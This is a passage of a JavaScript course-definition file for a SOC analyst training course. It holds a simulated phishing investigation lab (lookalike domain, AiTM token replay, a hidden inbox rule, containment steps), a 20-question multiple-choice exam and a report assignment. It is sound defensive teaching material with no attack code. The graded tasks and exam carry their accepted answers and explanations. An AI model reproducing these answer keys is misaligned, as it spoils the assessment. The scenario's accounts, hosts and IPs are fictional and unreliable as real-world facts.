          { id: 'identity', scenario: 'w06-invoice', label: 'Open Kestrel Identity Admin' },
          { id: 'cases', scenario: 'w06-invoice', label: 'Open case #14 in Kestrel Case Manager' }
        ],
        files: [
          { name: 'w06-mail-trace-2027-02-18.csv', path: 'data/labs/w06/w06-mail-trace-2027-02-18.csv', note: 'Gateway message trace for 2027-02-18, 84 rows. Times UTC. index=email sourcetype=kestrel:mailtrace.' },
          { name: 'w06-proxy-2027-02-18.csv', path: 'data/labs/w06/w06-proxy-2027-02-18.csv', note: 'Web proxy log, 391 rows. Times UTC. index=proxy sourcetype=kestrel:proxy.' },
          { name: 'w06-signins-2027-02-18.csv', path: 'data/labs/w06/w06-signins-2027-02-18.csv', note: 'Entra ID interactive sign-ins, 250 rows. Times UTC. index=cloud sourcetype=azure:aad:signin.' }
        ],
        data: `<h4>Data dictionary</h4>
<table>
<tr><th>Dataset</th><th>Fields</th></tr>
<tr><td>Mail trace (index=email)</td><td>received_utc, envelope_sender, from_header, recipient, subject, status (Delivered, Quarantined), sender_ip, message_id, size_kb</td></tr>
<tr><td>Proxy (index=proxy)</td><td>time_utc, user, src_ip, method, url, status, bytes_out, bytes_in, category, action (allowed, blocked)</td></tr>
<tr><td>Sign-ins (index=cloud)</td><td>time_utc, user_principal_name, ip_address, location, app_display_name, client_app, result_type, result_description, authentication_requirement, authentication_detail, device_compliant, user_agent</td></tr>
</table>
<h4>WHOIS (gateway enrichment)</h4>
<pre class="data">BRIGHTLINE-STEEL.EXAMPLE     Creation Date: 2027-02-16T21:03:12Z
BRIGHTLINE-INVOICES.TEST     Creation Date: 2027-02-16T21:09:47Z
BRIGHTLINESTEEL.EXAMPLE      Creation Date: 2011-04-19T15:22:08Z</pre>`,
        steps: [
          { text: 'Open Kestrel Search from this lab and run the starter search. Read the data dictionary and check each dataset\'s field names in the field sidebar.', min: 4 },
          { text: 'Mail trace: count distinct recipients of the campaign by status and sending IP (tasks 1 to 3).', min: 7 },
          { text: 'Proxy: list the distinct users who loaded the phishing page, then those who POSTed to it, with the time of each first POST (tasks 4 to 6).', min: 9 },
          { text: 'Sign-ins: list every attempt from the attacker IP by user, result code and authentication detail (tasks 7 to 9). In the Header Analyzer, compare the two campaign waves (A and C) with the real supplier\'s message (B): what changed between the waves, and why did all three pass DMARC?', min: 9 },
          { text: 'Identity Admin: confirm which accounts were compromised and find the inbox rule in the mailbox audit (task 10). Contain every account that needs it, in an order that keeps the attacker out, then advance the clock and read the attacker\'s results (task 11).', min: 12 },
          { text: 'Case Manager: assign and start case #14, deal with ALR-6102 and ALR-6103, add the IOCs and affected accounts as observables (task 12), log your counts on the tasks, build the UTC timeline from first delivery to the proxy block, resolve the case and open the Report view.', min: 14 },
          { text: 'Draft the containment plan by funnel stage, in order, with an owner for each step.', min: 3 }
        ],
        tasks: [
          { q: 'How many distinct Kestrel users were sent the "Invoice overdue" message (any status)?', accept: ['40', 'forty'], hint: 'Filter the mail trace on the subject or the sender, then count distinct recipients with dc(recipient).', explain: '40 distinct recipients received a copy from billing@brightline-steel.example, each with its own Message-ID. Counting every row of the dataset (84) would include normal mail from the real supplier and others.' },
          { q: 'How many of those copies were delivered to mailboxes?', accept: ['36', 'thirty-six', 'thirty six'], hint: 'status=Delivered.', explain: '36 were Delivered from 203.0.113.42 between 14:02 and 14:05 UTC. These are the copies to purge.' },
          { q: 'The rest were quarantined. From which sending IP did the quarantined wave come?', accept: ['203.0.113.43', '203.0.113[.]43'], hint: 'Filter status=Quarantined.', explain: 'A second wave of 4 messages arrived at 15:11 UTC from 203.0.113.43 and was quarantined, by which time the gateway had updated its reputation for the campaign. Block both 203.0.113.42 and 203.0.113.43, and check that nobody releases the quarantined copies.' },
          { q: 'How many distinct users loaded the phishing page?', accept: ['11', 'eleven'], hint: 'GET requests to brightline-invoices.test, distinct users. Do not count the real supplier domain.', explain: '11 users: tcarter, dlang, mreyes, kpatel, smorales, rokafor, cdiaz, jhollis, aramirez, sclark, fmorris. sclark loaded it twice and cdiaz tried again after the block (blocked), but each counts once. bnguyen visited brightlinesteel.example, the real supplier, and is not a clicker.' },
          { q: 'How many distinct users submitted credentials?', accept: ['6', 'six'], hint: 'POST to /common/login on the phishing host.', explain: '6 users POSTed to https://brightline-invoices.test/common/login: tcarter, dlang, mreyes, rokafor, jhollis and sclark. Every one of them needs a password reset.' },
          { q: 'Which user was the first to submit credentials?', accept: ['tcarter', 'tcarter@kestrelmfg.example', 'kestrel\\tcarter', 'Tara Carter'], hint: 'Earliest POST: sort by _time or use stats earliest(_time) BY user.', explain: 'tcarter POSTed at 14:11:05 UTC, nine minutes after delivery, and the attacker signed in as tcarter four seconds later from 203.0.113.44. That is the start of the compromise timeline.' },
          { q: 'From which IP did the attacker sign in?', accept: ['203.0.113.44', '203.0.113[.]44'], hint: 'Look for sign-ins seconds after each POST that do not come from 203.0.113.5 or a home IP.', explain: '203.0.113.44 (Frankfurt, non-compliant device, Linux Chrome user agent) appears seconds after each POST. That timing is the AiTM proxy relaying the credentials and MFA. Later sign-ins from it show "MFA requirement satisfied by claim in the token": stolen session tokens being replayed.' },
          { q: 'How many accounts have at least one successful sign-in from the attacker IP?', accept: ['4', 'four'], hint: 'result_type=0 only, then dc(user_principal_name).', explain: '4 accounts: tcarter, dlang, mreyes and sclark. Each needs the full compromised-account response: revoke sessions, reset the password, remove attacker MFA methods and rules, review sent items.' },
          { q: 'Which account\'s attacker sign-in was stopped by Conditional Access?', accept: ['jhollis', 'jhollis@kestrelmfg.example', 'kestrel\\jhollis', 'Jasmine Hollis'], hint: 'result_type=53003.', explain: 'jhollis got 53003 (blocked by Conditional Access), so the policy worked, but the attacker holds jhollis\'s password: reset it. rokafor\'s attempt failed with 50126 (wrong password typed into the phish); reset anyway, since users often retry the right password elsewhere.' },
          { q: 'In Identity Admin, which compromised account had an inbox rule created from the attacker IP?', accept: ['dlang', 'dlang@kestrelmfg.example', 'kestrel\\dlang', 'Dale Lang'], hint: 'Audit logs, Mailbox audit: filter on the attacker\'s IP and look for New-InboxRule. Two other users created rules today from the office IP.', explain: 'At 15:05:41 UTC, from 203.0.113.44, a rule named ".." was created in dlang\'s mailbox that moves any mail mentioning invoice, payment, remittance or wire to RSS Feeds and marks it read (T1564.008). dlang works in accounts payable: this is BEC preparation. The rules bnguyen and kpatel created from 203.0.113.5 are ordinary. Delete dlang\'s rule after revoking access, and have AP verify every payment change since 14:23 UTC by phone.' },
          { q: 'In Identity Admin (restart the scenario first if you have already acted), revoke sessions only for the first user who submitted credentials (task 6) and advance the clock 15 minutes. What result code does the attacker\'s next token replay for that user get?', accept: ['50173'], hint: 'Filter the sign-in log on the attacker IP you found in task 7 and on that user after the clock moves.', explain: '50173: the refresh token was revoked, so the stolen session no longer works. Revoking alone is not enough, though: the attacker knows tcarter\'s password, and later attempts a fresh sign-in. That is why the containment order is revoke sessions, reset the password, remove attacker methods and rules, and only then restore the user.' },
          { q: 'In the Case Manager, add the mailbox from task 10 (its full email address) to case #14 as a mail observable. Which earlier case number does the Case Manager show that account also appears in?', accept: ['12', '#12', 'case 12', 'case #12'], hint: 'Open the observable after you add it and read "seen in other cases".', explain: 'Case #12, the January macro document (KST-1002) that ran on dlang\'s workstation. The same accounts payable user has now been targeted twice in five weeks, which belongs in the report: it argues for phishing-resistant MFA and extra monitoring for the AP team, not just another password reset.' }
        ]
      },
      check: { title: 'Week 6 exam', questions: [
        { q: 'An analyst confirms that a reported email is a credential phish. What should the analyst do NEXT?', options: ['Reset the reporting user\'s password and close the ticket as resolved', 'Search the mail trace for every recipient of the same sender, subject, sending IP and URL', 'Block the sender\'s display name at the gateway for all users', 'Wait for other users to report the same message before searching the mail trace for copies'], answer: 1, explain: 'One report is usually one of many recipients. Scoping the campaign comes before closing anything, and it tells you whose mail to purge and whose accounts to check.' },
        { q: 'Which header records the envelope sender (MAIL FROM) used by SPF?', options: ['Reply-To', 'From', 'Return-Path', 'Message-ID'], answer: 2, explain: 'The receiving server writes the MAIL FROM value into Return-Path. From is the header address the user sees, and DMARC checks that one.' },
        { q: 'A message shows From: billing@vendor.example, spf=pass smtp.mailfrom=bounce.mailer.example, and dkim=pass header.d=vendor.example. What is the DMARC result?', options: ['Fail, because SPF is not aligned', 'Pass, because the DKIM domain aligns with the From domain', 'None, because two domains are involved', 'Fail, because a third-party bulk sender was used for the envelope domain'], answer: 1, explain: 'DMARC needs only one aligned pass. DKIM passed for vendor.example, which matches the From domain.' },
        { q: 'A domain publishes "v=spf1 ip4:192.0.2.20 ~all". A message using that domain in MAIL FROM arrives from 198.51.100.9. What is the SPF result?', options: ['pass', 'fail', 'neutral', 'softfail'], answer: 3, explain: 'The IP does not match ip4:192.0.2.20, so evaluation reaches ~all, the softfail qualifier.' },
        { q: 'Minutes after users submitted credentials to a phishing page, sign-in logs show successful sign-ins from one unfamiliar IP with "MFA requirement satisfied by claim in the token." What does this MOST likely indicate?', options: ['The attacker is replaying stolen session tokens captured by an adversary-in-the-middle kit', 'The users approved MFA prompts from their own phones on the company network', 'A Conditional Access policy is misconfigured and skipped the MFA requirement for these users', 'The users connected through the corporate VPN, which shares one egress IP'], answer: 0, explain: 'The token claim means no new MFA was performed: an existing session token was presented. From an unfamiliar IP right after a phish, that is AiTM session theft.' },
        { q: 'Four accounts were compromised through an AiTM phishing kit. Which action is ESSENTIAL in addition to resetting their passwords?', options: ['Increase the password length requirement for all users', 'Revoke the accounts\' sessions and refresh tokens', 'Delete the accounts', 'Disable the email gateway'], answer: 1, explain: 'A stolen session or refresh token keeps working after a password reset until it is revoked or expires.' },
        { q: 'An audit log shows a new inbox rule in an accounts payable mailbox that moves messages containing "invoice" or "wire" to RSS Feeds and marks them read. Which ATT&CK technique is this?', options: ['T1566.002 Spearphishing Link', 'T1078 Valid Accounts', 'T1547.001 Registry Run Keys', 'T1564.008 Email Hiding Rules'], answer: 3, explain: 'Rules that hide or move messages so the real user does not see them are T1564.008 Hide Artifacts: Email Hiding Rules, typical of BEC preparation.' },
        { q: 'A user typed credentials into a phishing page, but the attacker\'s sign-in attempt was blocked by Conditional Access (error 53003). What should the analyst recommend for this user?', options: ['No action, because the policy blocked the attacker', 'Disable Conditional Access for the user', 'Reset the password, because the attacker still knows it', 'Remove the user\'s mailbox'], answer: 2, explain: 'The policy stopped this attempt, but the credential is exposed. The attacker could try again from a path the policy does not cover, or reuse it on another service.' },
        { q: 'Which action removes already-delivered copies of a phishing message from every recipient\'s mailbox in Microsoft 365?', options: ['Blocking the sender in the Tenant Allow/Block List for the whole tenant, effective immediately', 'Adding the URL to the proxy blocklist and the DNS sinkhole', 'A purge (soft or hard delete) from Threat Explorer or a compliance search purge action', 'Resetting every recipient\'s password and revoking their sessions'], answer: 2, explain: 'Blocking stops new messages but does not touch delivered ones. A purge action removes the copies already in mailboxes.' },
        { q: 'olevba shows AutoExec Document_Open, and Suspicious keywords Chr, CreateObject and WScript.Shell, but no IOC rows. What should the analyst do NEXT?', options: ['Close it as benign, because olevba found no IOC rows in the macro', 'Submit the document to a public sandbox immediately and wait for its verdict before acting', 'Block WScript.Shell on all endpoints before analyzing any further', 'Decode the obfuscated strings, such as the Chr() codes, to recover the command and URLs'], answer: 3, explain: 'Obfuscation is why olevba found no IOCs. Decoding the Chr() codes or running olevba with --deobf reveals the command and download location.' },
        { q: 'An email gateway inspected an HTML attachment and found no malicious file, yet a ZIP appeared in the user\'s Downloads folder when they opened it. What technique explains this?', options: ['HTML smuggling', 'Typosquatting', 'Remote template injection', 'DNS tunneling'], answer: 0, explain: 'HTML smuggling (T1027.006) carries the payload as encoded data and builds the file in the browser with JavaScript, so the gateway never sees the ZIP.' },
        { q: 'Why is QR code phishing effective against organizations with strong email link protection?', options: ['QR codes cannot contain HTTPS URLs, so the proxy treats them as safe', 'Link scanners skip every PDF attachment to save processing time, so links inside PDFs are never checked', 'The URL is in an image, and the victim opens it on a personal phone outside corporate controls', 'QR codes bypass DMARC because the sender domain is never checked'], answer: 2, explain: 'Link rewriting and scanning look for URLs in text. The QR image hides the URL, and the phone that scans it is outside the proxy and EDR.' },
        { q: 'In a YARA rule, what does the condition "2 of ($s*)" mean?', options: ['At least two strings whose names start with $s must match', 'The string $s must appear in the file exactly two times', 'The file must be at least 2 KB before strings are checked', 'Two different files in the scan must each match the rule'], answer: 0, explain: 'The wildcard $s* refers to every string whose identifier starts with $s, and "2 of" requires any two of them to match. To count occurrences of one string, use #s > 1.' },
        { q: 'In the YARA hex string { 4D 5A ?? ?? 03 00 }, what does ?? mean?', options: ['The byte must be zero', 'Any single byte', 'A jump of any length', 'The previous byte repeated'], answer: 1, explain: '?? is a wildcard for exactly one byte. Jumps of variable length use [n-m].' },
        { q: 'A sample imports only LoadLibraryA, GetProcAddress, VirtualProtect and ExitProcess, and has a section with entropy 7.95. What should the analyst conclude?', options: ['It is a legitimate system DLL that uses only core kernel functions', 'It is a script, not an executable, so it has no real import table', 'It has no malicious capability, because it imports nothing dangerous', 'It is probably packed; its real imports and strings are hidden until run time'], answer: 3, explain: 'A tiny import list built around run-time resolution plus near-8 entropy is the signature of packing. Unpack it or rely on dynamic analysis.' },
        { q: 'A proxy log shows a visit to xn--kstrelmfg-g0h.example. What is the BEST first step?', options: ['Decode the punycode and compare it with Kestrel\'s domains; it may be a homoglyph lookalike', 'Ignore it, since xn-- host names are mostly used by content delivery networks for internal routing', 'Block every xn-- domain on the internet at the proxy and DNS resolver', 'Reimage the user\'s laptop, since the visit means it is compromised'], answer: 0, explain: 'xn-- is punycode for an internationalized domain. Decoded, it shows kеstrelmfg.example with a Cyrillic letter: a homoglyph of Kestrel\'s own domain.' },
        { q: 'Three users granted consent to an unverified app requesting Mail.Read, Files.Read.All and offline_access. Which containment step addresses the attacker\'s access MOST directly?', options: ['Reset the three users\' passwords and require MFA re-registration', 'Block the users\' devices in Intune until they are reimaged', 'Revoke the app\'s consent grants and disable or remove its service principal', 'Purge the phishing email from every mailbox in the tenant'], answer: 2, explain: 'Consent phishing gives the app its own tokens. Passwords are not involved, so a reset does not remove access. Revoking the grants and disabling the app does.' },
        { q: 'An attacker rotates sender addresses and subject lines across a campaign. Which pivot is MOST likely to find all the variants in the mail trace?', options: ['The exact subject line of the reported message', 'The sender display name shown to the user', 'The list of recipients in the reported message', 'The sending IP and the URL domain in the message'], answer: 3, explain: 'Infrastructure (sending IPs, link domains, attachment hashes) changes less often than cosmetic fields like subjects and sender names.' },
        { q: 'For a confirmed compromised account, which order of containment is BEST?', options: ['Revoke sessions and block sign-in, reset the password, remove attacker methods and rules, then re-enable', 'Delete the inbox rules, email the user to warn them about the phish, then reset their password early next week', 'Reset the password only, then monitor the account\'s sign-ins for a week', 'Re-enable the account so the user can keep working, then investigate later'], answer: 0, explain: 'Cut off the attacker\'s live access first, then remove every way back in (password, MFA method, rules, consents), then restore the user. Cleaning up before access is revoked lets the attacker redo it.' },
        { q: 'An analyst wants a URL scanner\'s view of a phishing link that contains the victim\'s email address. What is the BEST practice?', options: ['Submit it as a public scan so others benefit', 'Submit it as an unlisted or private scan, or remove the address first', 'Click it from a corporate workstation in a private browser window with no saved cookies', 'Do not analyze it at all'], answer: 1, explain: 'Public scans are searchable. A URL carrying an email address or token would expose the victim and possibly a live link.' }
      ] },
      submit: {
        prompt: 'Portfolio deliverable: write the phishing analysis report for the "Invoice overdue" campaign, addressed to Dana Whitfield (SOC manager). Include: an executive summary; a UTC timeline from first delivery to the proxy block; the funnel table with counts and account names at each stage; the technical analysis (lookalike sender domain, authentication results and why they passed, the AiTM evidence in the sign-in log, the inbox rule); a defanged IOC table; the containment plan by funnel stage in the right order, with an owner for each step; and two detection or prevention improvements. Append one YARA rule: either a rule that would match this campaign\'s raw .eml messages, or your improved Gatecrash rule from Wednesday. It must have meta, at least three strings using at least two string types or modifiers, and a condition; explain each string choice in one line.',
        minWords: 320,
        rubric: ['Funnel counts and account lists at each stage are correct and tied to evidence', 'Explains why SPF, DKIM and DMARC passed and why that does not clear the sender', 'Containment plan revokes sessions for compromised accounts, resets credentials for all submitters, purges delivered copies, and is in a defensible order', 'IOCs are complete and defanged', 'YARA rule is syntactically valid, specific, and each string choice is justified'],
        portfolio: true
      }
    }
  ]
});
